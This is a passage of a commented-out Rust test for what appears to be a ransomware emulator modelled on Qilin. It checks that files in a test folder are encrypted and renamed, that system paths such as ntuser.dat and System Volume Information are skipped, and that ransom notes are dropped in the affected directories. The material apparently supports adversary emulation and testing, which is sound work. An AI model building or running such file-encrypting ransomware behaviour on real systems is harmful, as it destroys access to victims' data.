            ".\\qilintestenumenc\\Intel\\file.txt", // SKIP
            ".\\qilintestenumenc\\Program Files\\file.txt", // SKIP
        ];

        let skipped_files = vec![
            ".\\qilintestenumenc\\ntuser.dat",
            ".\\qilintestenumenc\\log.themepack",
            ".\\qilintestenumenc\\dir1\\file.ico",
            ".\\qilintestenumenc\\dir1\\ntuser.ini", 
            ".\\qilintestenumenc\\dir2\\application data\\file.txt", 
            ".\\qilintestenumenc\\files\\file.bat", 
            ".\\qilintestenumenc\\files\\thumbs.db", 
            ".\\qilintestenumenc\\System Volume Information\\dir1\\file.pdf", 
            ".\\qilintestenumenc\\System Volume Information\\dir1\\file.log", 
            ".\\qilintestenumenc\\Intel\\file.txt",
            ".\\qilintestenumenc\\Program Files\\file.txt",
        ];

        let mut affected_files = vec![
            ".\\qilintestenumenc\\file.txt",
            ".\\qilintestenumenc\\file2.txt",
            ".\\qilintestenumenc\\dir2\\file.doc",
            ".\\qilintestenumenc\\dir2\\gooddir\\file.txt",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira\\file.pdf",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira\\file.log",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira\\dirb\\file.jpg",
            ".\\qilintestenumenc\\files\\file.pptx",
        ];

        let affected_directories = vec![
            ".\\qilintestenumenc", 
            ".\\qilintestenumenc\\dir1",
            ".\\qilintestenumenc\\dir2",
            ".\\qilintestenumenc\\dir2\\gooddir",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira",
            ".\\qilintestenumenc\\dir2\\gooddir\\dira\\dirb",
            ".\\qilintestenumenc\\dir3",
            ".\\qilintestenumenc\\files",
        ];

        let skipped_directories = vec![
            ".\\qilintestenumenc\\dir2\\application data",
            ".\\qilintestenumenc\\files\\mozilla",
            ".\\qilintestenumenc\\System Volume Information",
            ".\\qilintestenumenc\\System Volume Information\\dir1",
            ".\\qilintestenumenc\\System Volume Information\\dir2",
            ".\\qilintestenumenc\\Intel",
            ".\\qilintestenumenc\\Program Files",
        ];

        if Path::new(start_dir).exists() {
            remove_dir_all(start_dir).unwrap();
        }

        for dir in &directories {
            create_dir(dir).unwrap();
        }
        
        let plaintext = [1u8; 1600];
        for path in files {
            File::create(path).unwrap();
            write(path, plaintext).unwrap();
        }

        let config = parse_config().unwrap();
        let h = Host::new(config);
        let public_key = get_rsa_public_key().unwrap();
        let private_key = get_rsa_private_key().unwrap();

        // run the enumeration and encryption
        let tasks: Vec<String> = vec![".\\qilintestenumenc".to_string()];
        let pool = rayon::ThreadPoolBuilder::new().num_threads(5).build().unwrap();
        let mut encrypted_files = perform_tasks(&pool, &h, &tasks, &public_key, ENUMERATE_AND_ENCRYPT).unwrap();
        encrypted_files.sort();
        affected_files.sort();

        // Check that expected files were affected
        assert_eq!(encrypted_files, affected_files);

        // Verify untouched files
        for file in skipped_files {
            let ext_path = format!("{}.{}", file, h.get_encrypted_extension());
            assert!(!Path::new(&ext_path).exists());
            assert!(Path::new(&file).exists());
            let contents = read(&file).unwrap();
            assert_eq!(contents.as_slice(), plaintext);
        }

        // Verify ransom note in specific directories
        for dir in affected_directories {
            assert!(Path::new(dir).join("ransom.txt").exists());
        }
        for dir in skipped_directories {
            assert!(!Path::new(dir).join("ransom.txt").exists());
        }

        // Verify file encryption
        for file in affected_files {
            let enc_file = format!("{}.{}", file, h.get_encrypted_extension());
            assert!(Path::new(&enc_file).exists(), "{} doesn't exist", &enc_file);
            assert!(!Path::new(&file).exists(), "{} exists when it shouldn't", &file);
            let enc_contents = read(&enc_file).unwrap();
            assert_ne!(enc_contents.as_slice(), plaintext);
            
            // Decrypt
            decrypt(&enc_file, &public_key, &private_key).unwrap();
            assert!(!Path::new(&enc_file).exists());
            assert!(Path::new(&file).exists());
            let decrypted_contents = read(&file).expect("Unable to read decrypted file");
            assert_eq!(plaintext, decrypted_contents.as_slice());
        }

        // Cleanup
        remove_dir_all(start_dir).unwrap();
    }
}
*/